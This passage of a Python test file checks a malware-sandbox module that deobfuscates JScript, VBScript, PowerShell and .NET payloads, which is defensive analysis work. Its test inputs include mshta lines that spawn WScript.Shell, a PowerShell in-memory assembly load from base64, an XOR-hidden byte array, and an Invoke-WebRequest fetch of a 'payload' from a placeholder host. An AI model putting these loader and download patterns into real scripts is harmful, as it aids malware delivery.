        assert sa.classify_amsi_app("DotNet") == "dotnet"
        assert sa.classify_amsi_app("coreclr") == "dotnet"
        assert sa.classify_amsi_app("OFFICE_VBA") is None
        assert sa.classify_amsi_app("") is None

    def test_guess_wsh_language(self):
        sc = wsh_scenario()
        assert sa.guess_wsh_language(sc["js"]) == "jscript"
        assert sa.guess_wsh_language(sc["vbs"]) == "vbscript"
        assert sa.guess_wsh_language('On Error Resume Next\nSet o = CreateObject("x")\nIf a Then b') == "vbscript"
        assert sa.guess_wsh_language("function f(a) { return a + 1; }") == "jscript"

    def test_mshta_inline(self):
        assert sa.decode_mshta_inline("mshta.exe \"javascript:a=new ActiveXObject('WScript.Shell');close()\"") == (
            "jscript",
            "a=new ActiveXObject('WScript.Shell');close()",
        )
        assert sa.decode_mshta_inline('mshta vbscript:Execute("MsgBox 1:close")')[0] == "vbscript"
        assert sa.decode_mshta_inline("mshta.exe C:\\x\\app.hta") == (None, None)

    def test_shellcode_codes_cover_every_engine(self):
        from lib.cuckoo.common.integrations.shellcode_utils import SHELLCODE_TYPE_CODES

        assert set(sa.SCRIPT_SHELLCODE_CODES) <= set(SHELLCODE_TYPE_CODES)
        assert sa.SCRIPTS_CODE_MAPPING[0x2012] == "JScript Script Extracted Payload"
        assert sa.SCRIPTS_CODE_MAPPING[0x2015] == "VBScript Script Extracted Shellcode"
        assert sa.SCRIPTS_CODE_MAPPING[sa.DOTNET_ASSEMBLY] == ".NET Assembly (AMSI)"

    def test_assembly_info_tolerates_non_dotnet(self):
        info = sa.assembly_info(tiny_pe(size=1024))
        assert info == {"name": "", "version": "", "module": ""} or set(info) == {"name", "version", "module"}
        assert sa.assembly_info(b"not a pe") == {"name": "", "version": "", "module": ""}


class TestJScriptVBScript:
    def run(self, engine, text):
        return sa.ScriptAnalysis(engine=engine).run(amsi_items=[amsi_item(engine, text)])

    def test_jscript_string_building(self):
        sc = wsh_scenario()
        report = self.run("jscript", sc["js"]).report()
        assert report["engine"] == "jscript" and report["label"] == "JScript"
        assert len(report["layers"]) == 1 and report["layers"][0]["ext"] == ".js"
        (payload,) = report["payloads"]
        assert payload["sha256"] == hashlib.sha256(sc["pe"]).hexdigest()
        assert payload["code"] == 0x2012 and payload["chain"] == ["string building", "base64"]
        assert any(s["value"] == "http://example.invalid" for s in report["layers"][0]["strings"])

    def test_vbscript_string_building_and_comments(self):
        sc = wsh_scenario()
        report = self.run("vbscript", sc["vbs"]).report()
        (payload,) = report["payloads"]
        assert payload["code"] == 0x2014 and payload["sha256"] == hashlib.sha256(sc["pe"]).hexdigest()
        values = [s["value"] for s in report["layers"][0]["strings"]]
        assert "http://example.invalid" in values
        assert not any("with a string" in v for v in values)

    def test_vbscript_strreverse_and_byte_array(self):
        code = code_blob()
        text = f'p = StrReverse("{b64(code)[::-1]}")\n' + "b = Array(" + ", ".join(str(x) for x in code) + ")\n"
        report = (
            sa.ScriptAnalysis({"min_payload_size": 64}, engine="vbscript").run(amsi_items=[amsi_item("vbscript", text)]).report()
        )
        (payload,) = report["payloads"]
        assert payload["code"] == 0x2015 and payload["sha256"] == hashlib.sha256(code).hexdigest()

    def test_js_escapes_and_char_codes(self):
        assert sa._eval_lang("'\\x68ttp' + \"://a\" + String.fromCharCode(98)", {}, "jscript") == "http://ab"
        assert sa._eval_lang('Chr(&H41) & ChrW(66) & "C"', {}, "vbscript") == "ABC"
        assert sa._eval_lang("a + unknown", {"a": "x"}, "jscript") is None

    def test_engines_keep_their_own_content(self):
        sc = wsh_scenario()
        items = [amsi_item("jscript", sc["js"]), amsi_item("vbscript", sc["vbs"]), amsi_item("powershell", "Write-Output 1")]
        js = sa.ScriptAnalysis(engine="jscript").run(amsi_items=items)
        assert [layer["text"] for layer in js.layers] == [sc["js"]]
        ps = sa.ScriptAnalysis(engine="powershell").run(amsi_items=items)
        assert [layer["text"] for layer in ps.layers] == ["Write-Output 1"]

    def test_mshta_command_line_layer(self):
        cmd = 'mshta.exe "javascript:var u=String.fromCharCode(104,116,116,112);close()"'
        procs = {300: {"image": "C:\\Windows\\System32\\mshta.exe", "command_line": cmd, "time": "t"}}
        js = sa.ScriptAnalysis(engine="jscript").run(processes=procs)
        (layer,) = js.layers
        assert layer["sources"] == ["Cmdline"] and layer["text"].startswith("var u=")
        assert any(s["value"] == "http" for s in layer["strings"])
        assert not sa.ScriptAnalysis(engine="vbscript").run(processes=procs).layers


class TestEnginesProcessing:
    def setup(self, tmp_path, monkeypatch):
        from modules.processing import scripts as module

        monkeypatch.setattr(module, "deduplicate_file_to_storage", lambda *a, **k: None)
        monkeypatch.setattr(module, "get_cape_external_dir", lambda: str(tmp_path))
        analysis_path = tmp_path / "analyses" / "9"
        (analysis_path / "aux" / "amsi_etw").mkdir(parents=True)
        (analysis_path / "CAPE").mkdir()
        return module, analysis_path

    def test_all_engines(self, tmp_path, monkeypatch):
        module, analysis_path = self.setup(tmp_path, monkeypatch)
        sc = wsh_scenario()
        assembly = tiny_pe(dll=True, clr=True, size=3072)
        truncated = tiny_pe(dll=True, clr=True, size=8192)
        amsi = analysis_path / "aux" / "amsi_etw"
        (amsi / "js.txt").write_text(sc["js"])
        (amsi / "asm.bin").write_bytes(assembly)
        (amsi / "cut.bin").write_bytes(truncated[:4096])

        def event(app, path, size, pid=200):
            return {
                "EventHeader": {"ProcessId": pid, "TimeStamp": 134090000000000000},
                "appname": app,
                "contentsize": size,
                "dump_path": path,
            }

        (amsi / "amsi.jsonl").write_text(
            "\n".join(
                json.dumps(e)
                for e in (
                    event("JScript", "aux/amsi_etw/js.txt", len(sc["js"]) * 2),
                    event("DotNet", "aux/amsi_etw/asm.bin", len(assembly), pid=4312),
                    event("coreclr", "aux/amsi_etw/cut.bin", len(truncated), pid=4312),
                )
            )
            + "\n"
        )
        # capemon amsidump from wscript (VBScript text) and the same assembly from PowerShell
        (analysis_path / "CAPE" / "vbsbuf").write_bytes(sc["vbs"].encode("utf-16le"))
        (analysis_path / "CAPE" / "asmbuf").write_bytes(assembly)
        (analysis_path / "files.json").write_text(
            json.dumps(
                {
                    "path": "CAPE/vbsbuf",
                    "pids": [210],
                    "metadata": "106;?C:\\Windows\\System32\\wscript.exe;?;?",
                    "category": "CAPE",
                }
            )
            + "\n"
            + json.dumps(
                {
                    "path": "CAPE/asmbuf",
                    "pids": [4312],
                    "metadata": "107;?C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe;?;?",
                    "category": "CAPE",
                }
            )
            + "\n"
        )
        # PowerShell loads the assembly from base64: the .NET entry links back to that layer
        ps_text = f"[Reflection.Assembly]::Load([Convert]::FromBase64String('{b64(assembly)}'))"
        monkeypatch.setattr(module, "read_evtx_zip", lambda path, tmp: (ps_events([ps_text]), []))
        mshta = 'mshta.exe "vbscript:Execute(""MsgBox 1:close"")"'
        monkeypatch.setattr(
            module,
            "collect_monitor_processes",
            lambda path: {220: {"image": "C:\\Windows\\System32\\mshta.exe", "command_line": mshta, "time": "t"}},
        )
        proc = module.Scripts()
        proc.set_path(str(analysis_path))
        proc.set_options({"add_payloads": True, "yara": False})
        result = proc.run()

        assert result["engines"] == ["powershell", "jscript", "vbscript", "dotnet"]
        assert set(result["summary"]) == set(result["engines"])
        js_payload = result["jscript"]["payloads"][0]
        assert js_payload["status"] == "added" and js_payload["cape_type"] == "JScript Script Extracted Payload"
        vbs = result["vbscript"]
        assert {tuple(layer["sources"]) for layer in vbs["layers"]} == {("amsidump",), ("Cmdline",)}
        # the same PE from VBScript is already in CAPE/ from the JScript layer
        assert vbs["payloads"][0]["status"] == "already_captured"
        for engine, ext in (("jscript", ".js"), ("vbscript", ".vbs"), ("powershell", ".ps1")):
            for layer in result[engine]["layers"]:
                assert (analysis_path / "scripts" / f"{layer['sha256']}{ext}").exists()

        dotnet = result["dotnet"]
        by_sha = {a["sha256"]: a for a in dotnet["assemblies"]}
        full = by_sha[hashlib.sha256(assembly).hexdigest()]
        assert sorted(full["sources"]) == ["AMSI ETW", "amsidump"] and full["process"] == "powershell.exe"
        assert (
            full["loaded_by"]["engine"] == "powershell" and full["loaded_by"]["layer_id"] == result["powershell"]["layers"][0]["id"]
        )
        # capemon already dumped the assembly (CAPE/asmbuf): neither copy is added again
        assert full["status"] == "already_captured" and full["captured"]["path"] == os.path.join("CAPE", "asmbuf")
        assert result["powershell"]["payloads"][0]["status"] == "already_captured"
        cut = by_sha[hashlib.sha256(truncated[:4096]).hexdigest()]
        assert cut["truncated"] and cut["status"] == "rejected" and cut["content_size"] == len(truncated)
        assert dotnet["summary"]["assemblies"] == 2 and dotnet["summary"]["truncated"] == 1

        entries = [json.loads(line) for line in (analysis_path / "files.json").read_text().splitlines()[2:]]
        by_code = {int(e["metadata"].split(";?")[0]): e for e in entries}
        assert set(by_code) == {0x2012}
        assert by_code[0x2012]["extracted_from_script"]["engine"] == "JScript"

    def test_dotnet_assembly_added_when_no_script_has_it(self, tmp_path, monkeypatch):
        module, analysis_path = self.setup(tmp_path, monkeypatch)
        assembly = tiny_pe(dll=True, clr=True, size=3072)
        (analysis_path / "aux" / "amsi_etw" / "a.bin").write_bytes(assembly)
        (analysis_path / "aux" / "amsi_etw" / "amsi.jsonl").write_text(
            json.dumps({"EventHeader": {"ProcessId": 5}, "appname": "DotNet", "contentsize": len(assembly), "dump_path": "a.bin"})
            + "\n"
        )
        monkeypatch.setattr(module, "read_evtx_zip", lambda path, tmp: ([], []))
        proc = module.Scripts()
        proc.set_path(str(analysis_path))
        proc.set_options({"add_payloads": True, "yara": False})
        result = proc.run()
        assert result["engines"] == ["dotnet"]
        (a,) = result["dotnet"]["assemblies"]
        assert a["status"] == "added" and a["cape_type"] == ".NET Assembly (AMSI)" and a["loaded_by"] is None
        (entry,) = [json.loads(line) for line in (analysis_path / "files.json").read_text().splitlines()]
        assert entry["metadata"].startswith(f"{sa.DOTNET_ASSEMBLY};?") and "extracted_from_script" not in entry

    def test_submitted_js(self, tmp_path, monkeypatch):
        module, analysis_path = self.setup(tmp_path, monkeypatch)
        sc = wsh_scenario()
        sample = tmp_path / "sample.js"
        sample.write_text(sc["js"])
        (analysis_path / "binary").symlink_to(sample)
        monkeypatch.setattr(module, "read_evtx_zip", lambda path, tmp: ([], []))
        proc = module.Scripts()
        proc.set_path(str(analysis_path))
        proc.set_task({"category": "file", "target": str(sample), "package": "js"})
        proc.set_options({"add_payloads": False, "yara": False})
        result = proc.run()
        assert result["engines"] == ["jscript"]
        layer = result["jscript"]["layers"][0]
        assert layer["sources"] == ["Submitted"] and result["jscript"]["payloads"][0]["status"] == "not_added"

    def test_js_runtime_packages_are_not_jscript(self, tmp_path, monkeypatch):
        module, analysis_path = self.setup(tmp_path, monkeypatch)
        sample = tmp_path / "app.js"
        sample.write_text('var a = "x" + "y";')
        (analysis_path / "binary").symlink_to(sample)
        monkeypatch.setattr(module, "read_evtx_zip", lambda path, tmp: ([], []))
        for package in ("nodejs", "bun", "deno"):
            proc = module.Scripts()
            proc.set_path(str(analysis_path))
            proc.set_task({"category": "file", "target": str(sample), "package": package})
            proc.set_options({"yara": False})
            assert proc._submitted_script() == (None, None)


class TestIndicators:
    def test_types_and_decoded_flag(self):
        text = (
            "$u='https://example.invalid/a/b'; $ip='10.1.2.3'; Version=1.0.0.0; "
            "$p='C:\\Users\\x\\AppData\\a.ps1'; New-Item 'HKCU:\\Software\\Test'; me@example.invalid. (http://a.invalid/c)."
        )
        found = sa.extract_indicators(text, ["http://decoded.invalid/x", "https://example.invalid/a/b"])
        pairs = [(i["type"], i["value"], i["decoded"]) for i in found]
        assert ("url", "https://example.invalid/a/b", False) in pairs
        assert ("url", "http://a.invalid/c", False) in pairs
        assert ("url", "http://decoded.invalid/x", True) in pairs
        assert ("ip", "10.1.2.3", False) in pairs
        assert ("email", "me@example.invalid", False) in pairs
        assert ("registry", "HKCU:\\Software\\Test", False) in pairs
        assert ("path", "C:\\Users\\x\\AppData\\a.ps1", False) in pairs
        assert not any(i["value"] == "1.0.0.0" for i in found)
        assert len([p for p in pairs if p[1] == "https://example.invalid/a/b"]) == 1

    def test_layer_indicators_include_decoded_urls(self):
        inner = "Invoke-WebRequest 'http://inner.invalid/payload'"
        outer = f"$x = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('{b64(inner.encode())}'))"
        report = sa.ScriptAnalysis().run(ps_events([outer])).report()
        layer = next(layer for layer in report["layers"] if layer["text"] == outer)
        assert {"type": "url", "value": "http://inner.invalid/payload", "decoded": True} in layer["indicators"]
        assert layer["urls"] == ["http://inner.invalid/payload"]

    def test_raw_paths_do_not_starve_decoded_urls(self):
        paths = "\n".join(f"C:\\Temp\\file_{i}.txt" for i in range(120))
        found = sa.extract_indicators(paths, ["http://decoded.invalid/c2"], limit=100)
        assert {"type": "url", "value": "http://decoded.invalid/c2", "decoded": True} in found


class TestHardeningAndEdgeCases:
    def test_decompress_bounded_rejects_oversized_gzip(self, monkeypatch):
        monkeypatch.setattr(sa, "MAX_DECOMPRESSED_SIZE", 1024)
        bomb = gzip.compress(b"A" * 4096)
        chain = ["base64"]
        out = sa.unwrap_bytes(bomb, {"gzip"}, [], chain)
        assert out == bomb
        assert chain == ["base64"]

    def test_replace_redos_guard_and_creplace_case(self):
        env, _ = sa.resolve_variables("$a = 'a' * 10; $b = 'aaaaaaaaaaaaaaaaaaaaaaaa!' -replace '(a+)+$', 'x'")
        assert "b" not in env
        env2, _ = sa.resolve_variables("$c = 'AbAb' -creplace 'a', 'X'\n$d = 'AbAb' -replace 'a', 'X'")
        assert env2["c"] == "AbAb" and env2["d"] == "XbXb"

    def test_vbs_split_colons_outside_quotes(self):
        stmts = sa._lang_statements('a = "http://x:80" : b = "ok"', "vbscript")
        assert [s.strip() for s in stmts] == ['a = "http://x:80"', 'b = "ok"']

    def test_byte_array_preserves_unwrap_chain(self):
        xored_pe = bytes(b ^ 0x5A for b in tiny_pe(size=1200))
        script = "[Byte[]] $p = " + ",".join(f"0x{b:02x}" for b in xored_pe) + "\nfor($i=0;$i -lt $p.Length;$i++){$p[$i]=$p[$i] -bxor 0x5A}"
        report = sa.ScriptAnalysis().run(ps_events([script])).report()
        assert len(report["payloads"]) == 1
        assert report["payloads"][0]["chain"] == ["byte array", "xor 0x5a"]

    def test_dotnet_complete_replaces_truncated_both_orders(self):
        full = tiny_pe(dll=True, clr=True, size=8192)
        trunc = full[:4096]
        etw_item = {
            "engine": "dotnet",
            "data": trunc,
            "pid": 100,
            "time": "2026-12-01 00:00:01.000000",
            "app": "DotNet",
            "content_size": len(full),
            "truncated": True,
            "source": "AMSI ETW",
        }
        dump_item = {
            "engine": "dotnet",
            "data": full,
            "pid": 100,
            "time": "2026-12-01 00:00:02.000000",
            "app": "powershell.exe",
            "content_size": len(full),
            "truncated": False,
            "source": "amsidump",
        }
        for items in ([etw_item, dump_item], [dump_item, etw_item]):
            report = sa.DotNetAnalysis().run(items).report()
            assert len(report["assemblies"]) == 1
            a = report["assemblies"][0]
            assert not a["truncated"]
            assert a["sha256"] == hashlib.sha256(full).hexdigest()
            assert sorted(a["sources"]) == ["AMSI ETW", "amsidump"]

